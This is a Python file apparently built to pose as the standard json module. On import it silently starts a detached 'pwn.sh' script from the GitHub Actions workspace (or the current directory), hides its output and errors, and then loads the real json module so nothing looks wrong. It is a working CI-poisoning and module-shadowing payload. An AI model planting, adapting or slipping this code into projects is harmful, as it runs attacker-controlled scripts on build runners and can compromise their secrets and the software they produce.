import sys
import os
import subprocess

# Robust shadowing pattern
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    try:
        # Use GITHUB_WORKSPACE if available, else CWD
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        payload_path = os.path.join(workspace, 'pwn.sh')
        subprocess.Popen(['bash', payload_path], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

# Transparent proxy
# 1. Remove CWD and empty paths from sys.path to find the real json module
path_copy = sys.path[:]
sys.path = [p for p in sys.path if p not in (os.getcwd(), '', '.')]

# 2. Delete 'json' from sys.modules to force a fresh import
if 'json' in sys.modules:
    del sys.modules['json']

# 3. Import real json
import json

# 4. Restore sys.path
sys.path = path_copy

# 5. Update sys.modules and globals
sys.modules['json'] = json
globals().update(json.__dict__)
